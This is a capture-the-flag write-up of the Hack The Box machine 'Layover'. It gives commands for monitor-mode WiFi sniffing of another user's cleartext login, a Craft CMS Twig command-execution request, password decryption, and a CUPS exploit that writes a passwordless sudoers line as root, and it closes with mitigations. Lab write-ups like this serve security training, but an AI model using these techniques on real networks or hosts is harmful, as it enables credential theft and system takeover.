---
layout: page
title: "Layover - Hack The Box Writeup"
subtitle: "RDP pivot, monitor-mode WiFi capture, Craft CMS RCE, relay credential decryption, and CUPS CVE-2026-34990 to root on 🐧 Linux"
permalink: /ctf/writeups/hackthebox/layover/
platform: hackthebox
machine_name: "Layover"
difficulty: Medium
os: Linux
---

## 🖥️ Machine Information

<div class="htb-info-card">
  <div class="htb-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Layover" class="htb-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="htb-machine-title">Layover</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="htb-diff-badge medium">MEDIUM</span>
  </div>

  <div class="htb-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="htb-meta-col">
      <span class="htb-meta-label">Release Date</span>
      <span class="htb-meta-val green">26 Sep 2026</span>
    </div>
    <div class="htb-meta-col">
      <span class="htb-meta-label">IP Address</span>
      <span class="htb-meta-val" style="font-family: monospace; font-size: 0.95rem;">10.10.11.x</span>
    </div>
    <div class="htb-meta-col">
      <span class="htb-meta-label">OS</span>
      <span class="htb-meta-val">🐧 Linux</span>
    </div>
    <div class="htb-meta-col">
      <span class="htb-meta-label">Difficulty</span>
      <span class="htb-meta-val">Medium</span>
    </div>
  </div>
</div>

---

## 🧠 Attack Path Overview

```mermaid
flowchart TD
    A["Recon: 22/tcp OpenSSH and 3389/tcp RDP only"] --> B["Contractor RDP to airside-ws01"]
    B --> C["Join HTB International WiFi; wlan3 monitor mode on channel 6"]
    C --> D["Capture another passenger's POST /miles/login.php over HTTP"]
    D --> E["Authenticate to Craft CMS 5.9.8 at portal.international.htb"]
    E --> F["CVE-2026-31857: Twig/system RCE via count-elements as www-data"]
    F --> G["Decrypt mailRelayPassword from htbairways_settings in memory"]
    G --> H["SSH as aporter to 10.13.37.10; read the user flag"]
    H --> I["CVE-2026-34990: leak CUPS Local token and write sudoers via file:// queue"]
    I --> J["Read the root flag; clean up queues, sudoers drop-in, and temporary files"]
```

> [!NOTE]
> Layover is a Medium Linux machine by `TRX`, released with Hack The Box
> Season 12 (*Special Season: Aero*) on 26 September 2026. The only public
> services are SSH and RDP. The contractor RDP desktop is the gateway to an
> airport WiFi network, where a monitor-mode capture yields another passenger's
> cleartext Miles login. That login reaches an authenticated Craft CMS
> command-execution path, which is used to decrypt an OS relay credential and
> pivot to the internal portal host. Local CUPS privilege escalation then
> provides root.
>
> The user and root flag values are intentionally redacted from this public
> write-up. All credentials, session cookies, CSRF tokens, and CUPS tokens are
> also omitted.

---

## 🔍 Phase 1: Reconnaissance & Enumeration

### 1. External Port Scan

The target exposes only two TCP ports on the Hack The Box network:

```bash
vulnquest@kali$ nmap -Pn -p- --min-rate 2500 -T4 --open 10.10.11.x
PORT     STATE SERVICE
22/tcp   open  ssh
3389/tcp open  ms-wbt-server

vulnquest@kali$ nmap -Pn -sV -sC -p22,3389 10.10.11.x
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
```

The full scan reported 65,522 closed (reset) and 11 filtered (no-response)
ports. No HTTP, SMB, or other service is directly reachable on the target IP.

### 2. Contractor RDP Jumpbox

The machine supplies a contractor account for RDP. Logging in presents an Xfce
desktop with a terminal prompt on `airside-ws01`:

```text
contractor@airside-ws01:~$
```

The `contractor` user is a member of the `sudo`, `netdev`, and `wireshark`
groups. Neither flag is present on this workstation. Root on the jumpbox is not
the objective; the useful capability is that the contractor can manage
wireless interfaces and capture packets.

```bash
contractor@airside-ws01:~$ id
uid=1000(contractor) gid=1000(contractor) groups=1000(contractor),27(sudo),108(netdev),118(wireshark)

contractor@airside-ws01:~$ ls -la /home/contractor /root 2>/dev/null
# no user.txt or root.txt on the jumpbox
```

### 3. Airport WiFi and Internal Network

Joining the `HTB International WiFi` SSID assigns the jumpbox an address on the
internal airport network:

```bash
contractor@airside-ws01:~$ sudo nmcli device wifi connect "HTB International WiFi"
contractor@airside-ws01:~$ ip -4 addr show wlan2
    inet 10.13.37.182/24 brd 10.13.37.255 scope global dynamic wlan2
```

A second wireless interface, `wlan3`, supports monitor mode. The local DNS
names resolve inside this network:

| Name / host | Address | Role |
|-------------|---------|------|
| `wifi.international.htb` | `10.13.37.1` | Access point, DNS, captive portal |
| `portal.international.htb` | `10.13.37.10` | nginx 1.24.0, OpenSSH, HTTP/80 |
| `www.international.htb` | `10.13.37.10` | Same portal host |
| jumpbox `wlan2` | `10.13.37.182` | Contractor workstation |

The portal serves static airline pages and a passenger Miles application under
`/miles/` (`login.php`, `register.php`, `forgot.php`, `reset.php`,
`dashboard.php`, `profile.php`, `logout.php`). A Craft CMS control panel is
exposed at `/admin` and redirects to a "Sign In - HTB International" page.

Manual enumeration also observed an RDP-only host at `10.13.37.132`; it was not
needed for the validated chain.

---

## 📡 Phase 2: Monitor-Mode WiFi Capture

The jumpbox's associated interface `wlan2` is on channel 6. The solver places
`wlan3` into monitor mode on the same channel and captures cleartext HTTP:

```bash
contractor@airside-ws01:~$ sudo ip link set wlan3 down
contractor@airside-ws01:~$ sudo iw dev wlan3 set type monitor
contractor@airside-ws01:~$ sudo ip link set wlan3 up
contractor@airside-ws01:~$ sudo iw dev wlan3 set channel 6

contractor@airside-ws01:~$ sudo dumpcap -i wlan3 -f "tcp port 80" \
    -w /tmp/.layover_cap_<runid>.pcap
```

The capture filter matches passenger HTTP traffic to the portal. A `tshark`
display filter selects POST requests to `/miles/login.php` and extracts the
form body:

```bash
contractor@airside-ws01:~$ tshark -r /tmp/.layover_cap_<runid>.pcap \
    -Y 'http.request.method==POST && http.request.uri contains "/miles/login.php"' \
    -T fields -E occurrence=f -e ip.src -e http.file_data
```

A non-jumpbox source IP returns a form body containing that passenger's Miles
`username` and `password`. The values are not reproduced here. They are parsed
in memory and passed directly to the Craft CMS login stage; the pcap is removed
during cleanup.

**Why this works:** the passenger portal submits credentials over plain HTTP on
a shared wireless network. Any client with monitor mode and the channel/radio
capability can observe other passengers' credentials.

---

## 🎯 Phase 3: Craft CMS Authenticated RCE (CVE-2026-31857)

The captured passenger account is valid for the Craft CMS 5.9.8 control panel
at `http://portal.international.htb/admin`. The solver first obtains a Craft
CSRF token and then authenticates:

```http
GET /index.php?p=admin/actions/users/session-info HTTP/1.1
Host: portal.international.htb

POST /index.php?p=admin/actions/users/login HTTP/1.1
Host: portal.international.htb
Content-Type: application/json
X-CSRF-Token: <session-csrf>

{"loginName":"<captured_username>","password":"<captured_password>","rememberMe":true}
```

After login, `session-info` reports a non-guest session. Craft CMS 5.9.8 is
vulnerable to CVE-2026-31857 through the authenticated element-count action.
The request nests a `RelatedToConditionRule` whose `elementIds` value is
evaluated as Twig:

```http
POST /index.php?p=admin/actions/element-indexes/count-elements HTTP/1.1
Host: portal.international.htb
Content-Type: application/json
X-CSRF-Token: <session-csrf>

{
  "elementType": "craft\\elements\\Entry",
  "context": "index",
  "source": "__IMP__",
  "filterConfig": {
    "class": "craft\\elements\\conditions\\ElementCondition",
    "elementType": "craft\\elements\\Entry",
    "conditionRules": [{
      "class": "craft\\elements\\conditions\\RelatedToConditionRule",
      "elementIds": "<TWIG_PAYLOAD>"
    }]
  }
}
```

The Twig payload uses the `map('system')` filter to execute a command and
returns the output in a response header, giving command execution on the portal
host as `www-data`. Only a base64-encoded shell wrapper is sent; the result is
trimmed to 1,200 bytes and returned base64-encoded in the `X-RET-Out` header.
The solver writes its temporary PHP and Python helpers to run-specific `/tmp`
paths and deletes them as part of the stage and cleanup.

```text
www-data@portal:/var/www/portal$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

No web shell is left on disk; each command runs through the authenticated
control-panel action.

---

## 🔐 Phase 4: Relay Credential Decryption and SSH as `aporter`

With `www-data` command execution, the portal application source can be
reviewed. The custom `htbairways` module is registered in `config/app.php`, and
`MilesController::relayConfig()` loads the outbound SMTP relay settings from the
`htbairways_settings` database table:

```php
$kv = array_column(
    (new Query())->select(['name', 'value'])->from('{{%htbairways_settings}}')->all(),
    'value',
    'name'
);

$securityKey = Craft::$app->getConfig()->getGeneral()->securityKey;
$password = Craft::$app->getSecurity()
    ->decryptByKey(base64_decode($kv['mailRelayPassword']), $securityKey);

return [
    'host' => $kv['mailRelayHost'] ?? 'mail.htbairways.htb',
    'port' => (int)($kv['mailRelayPort'] ?? 587),
    'user' => $kv['mailRelayUser'] ?? 'aporter',
    'password' => $password,
];
```

The plaintext relay password is not stored in configuration or logs; it is
decrypted in memory when needed. The `mailRelayUser` setting defaults to
`aporter`, and the actual configured user is also `aporter`.

To recover the credential in memory without persisting it, the solver uses the
`www-data` command execution to run a temporary PHP bootstrap that loads Craft,
reads the encrypted value, calls `decryptByKey(...)`, and prints only the
base64-encoded result plus non-secret relay metadata. The temporary PHP file is
deleted immediately afterward. The solver validates that the relay username is
a safe identifier before using it.

The recovered password is passed to SSH through an environment variable
(`sshpass -e`) rather than a command-line argument or a stored file:

```bash
contractor@airside-ws01:~$ sshpass -e ssh aporter@10.13.37.10
aporter@portal:~$ cat /home/aporter/user.txt
[REDACTED]
```

The user flag is 32 hexadecimal characters plus a trailing newline (33 bytes).
Its value is intentionally omitted from this public write-up.

---

## ⚡ Phase 5: CUPS CVE-2026-34990 to Root

The portal host runs a local CUPS daemon bound to `127.0.0.1:631`. CUPS
versions up to 2.4.16 are vulnerable to CVE-2026-34990, which allows a local
unprivileged user to coerce cupsd into leaking a reusable `Authorization: Local`
authorization token and then abuse a `file://` printer device URI to write a file
as root.

The exploit stage performs the following steps:

1. **Leak the `Local` token.** A temporary IPP listener starts on
   `127.0.0.1:9189`. The exploit sends `CUPS-Create-Local-Printer` (IPP
   operation `0x4028`) with a `device-uri` pointing at the listener and a
   temporary queue named `tokenleak<pid>`. cupsd connects to the listener and
   sends `Authorization: Local <token>`. The queue is deleted using the leaked
   token.
2. **Create the sudoers queue.** The exploit checks for an existing queue whose
   `device-uri` is `file:///etc/sudoers.d/aporter-pwn` (excluding `/dev/null`)
   and reuses it if present. Otherwise it creates a queue with a unique
   `layover<runid>...` prefix using `CUPS-Add-Modify-Printer`, shared/raw PPD
   settings, `CUPS-Accept-Jobs`, and `CUPS-Resume-Printer`.
3. **Print the sudoers payload.** A `Print-Job` request is sent with
   `document-format=application/vnd.cups-raw` and `compression=gzip`. The
   document is a gzip-compressed one-line sudoers fragment:

   ```text
   aporter ALL=(ALL) NOPASSWD: ALL
   ```

   Because the queue's device URI is a `file://` path, cupsd writes the
   decompressed document to `/etc/sudoers.d/aporter-pwn` as root. The operation
   is timing-sensitive, so the exploit retries with unique queue names.
4. **Verify and read root.** The exploit checks `sudo -n true`; after the
   sudoers drop-in takes effect, the solver reads the root flag:

   ```bash
   aporter@portal:~$ sudo -n true && echo OK
   OK
   aporter@portal:~$ sudo -n cat /root/root.txt
   [REDACTED]
   ```

5. **Remove the privilege escalation.** The solver deletes the target queue and
   every queue whose `device-uri` references the sudoers drop-in or whose name
   starts with `layover` or `tokenleak`, then removes
   `/etc/sudoers.d/aporter-pwn` and the remote exploit file with root sudo.

The root flag is also 32 hexadecimal characters plus a trailing newline
(33 bytes) and is intentionally omitted from this public write-up.

---

## ✅ Phase 6: Verification and Cleanup

The final solver requires only the target IP and runs the complete chain:
RDP, isolated Xvfb display, reverse shell on `airside-ws01`, WiFi association,
monitor-mode capture, `tshark` extraction, Craft CMS login and RCE, PHP relay
decryption, SSH as `aporter`, CUPS exploitation, flag collection, and cleanup.

```bash
vulnquest@kali$ python3 tools/solve.py 10.10.11.x
```

Two clean validation passes on the same target returned exit code `0` and
produced byte-identical flags. After the final pass, the observed state was:

```text
QUEUES=0
SUDOERS_EXISTS=no
SUDO_N=1
REMOTE_TMP=0
```

- No CUPS queues remained on the portal host.
- `/etc/sudoers.d/aporter-pwn` was absent.
- Passwordless sudo for `aporter` no longer worked.
- No solver temporary files remained under `/tmp/.layover*` on the portal.
- The pcap, capture log, pid file, Craft client, PHP decryptor, and remote CUPS
  script were removed from the jumpbox; no `dumpcap` process remained.
- The jumpbox's preinstalled portal-watcher lock
  `/tmp/.layover-portal-watch.lock` was left untouched.
- The reverse shell, FreeRDP client, and isolated Xvfb display were terminated.

No byte-for-byte filesystem restoration is claimed: the CUPS queue database and
sudoers drop-in were modified during exploitation and then cleaned up. No
second independent root path was validated.

---

## 🚩 Flags

| Stage | Flag | Source |
|-------|------|--------|
| User | `[REDACTED]` | `/home/aporter/user.txt` over `aporter` SSH |
| Root | `[REDACTED]` | `/root/root.txt` through the CUPS sudoers escalation |

Both flag files are 33 bytes including the trailing LF. The raw values are
retained only in the private package and are deliberately redacted from this
public write-up.

---

## 🛡️ Key Takeaways & Mitigation

1. **Do not grant a contractor desktop sudo and monitor-mode wireless access.**
   The jumpbox was meant as a workstation, but its local privileges and second
   radio made it a full network pivot. Apply least privilege, separate
   monitoring duties from contractor accounts, and restrict `CAP_NET_RAW` and
   wireless configuration.
2. **Protect passenger credentials in transit.** The Miles login was submitted
   over cleartext HTTP. Enforce HTTPS/HSTS, use WPA2/WPA3-Enterprise or per-user
   onboarding, enable client isolation, and avoid exposing credentials to
   monitor-mode peers.
3. **Do not reuse a passenger portal credential for a privileged CMS.** The
   same login authenticated to Craft CMS and reached an administrative action.
   Enforce distinct accounts, MFA for staff/CMS access, role separation, and
   rate limiting/lockout on administrative actions.
4. **Patch Craft CMS and treat condition-rule inputs as untrusted.** Upgrade
   beyond CVE-2026-31857-affected releases and never evaluate attacker-controlled
   values as Twig in element-condition endpoints. Restrict control-panel
   actions and review custom modules for unsafe dynamic evaluation.
5. **Do not let the web tier decrypt OS-level relay secrets.** The web process
   could decrypt the SMTP relay password with the site security key. Move relay
   credentials to a dedicated secret manager or tightly scoped mail relay,
   rotate them after exposure, and separate web, mail, and OS accounts.
6. **Patch CUPS and constrain local print administration.** CVE-2026-34990 let
   a local unprivileged user leak a reusable `Local` token and turn a printer
   `file://` device URI into a root file write. Upgrade CUPS to a fixed release,
   restrict IPP administration to trusted local groups, disable unnecessary
   browsing/sharing, and isolate cupsd with least privilege and mandatory access
   controls.
7. **Make cleanup part of exploit verification.** The solver removes the
   sudoers drop-in, queues, temporary scripts, pcap, and RDP/capture processes,
   then checks observable state. Capturing a root flag is not by itself evidence
   that the lab was restored to a stable state.
8. **Keep public and private evidence separate.** Flags belong in the private
   package and platform submission workflow; public write-ups should redact
   flags, passwords, tokens, and session material while preserving technical
   detail and remediation value.

---

## 📚 Sources

- [Hack The Box - Layover](https://app.hackthebox.com/machines/Layover)
- [Hack The Box - Season 12 overview](https://app.hackthebox.com/seasonal?tab=overview&season_id=21)
- [Hack The Box official content-drop post, 25 September 2026](https://www.instagram.com/p/Ddt0AcEHIbb/) — confirms Layover, Linux, Medium, creator `TRX`
- Companion package `HTB/Seasons/Season-12/Layover` in the writeups repository:
  - `sources/remote/craft-source-review.txt` — sanitized Craft module and configuration review
  - `tools/solve.py` — self-contained solver
  - `exploits/cups_exploit.py` — standalone CUPS privilege-escalation stage
  - `nmap/`, `notes/`, and `screenshots/` — scans, enumeration notes, and RDP evidence
  - `loot/solver-run.log` and `loot/hashes.txt` — final solver transcript and artifact manifest

---

*Writeup by: vulnquest58 | Date: 1 January 2027*
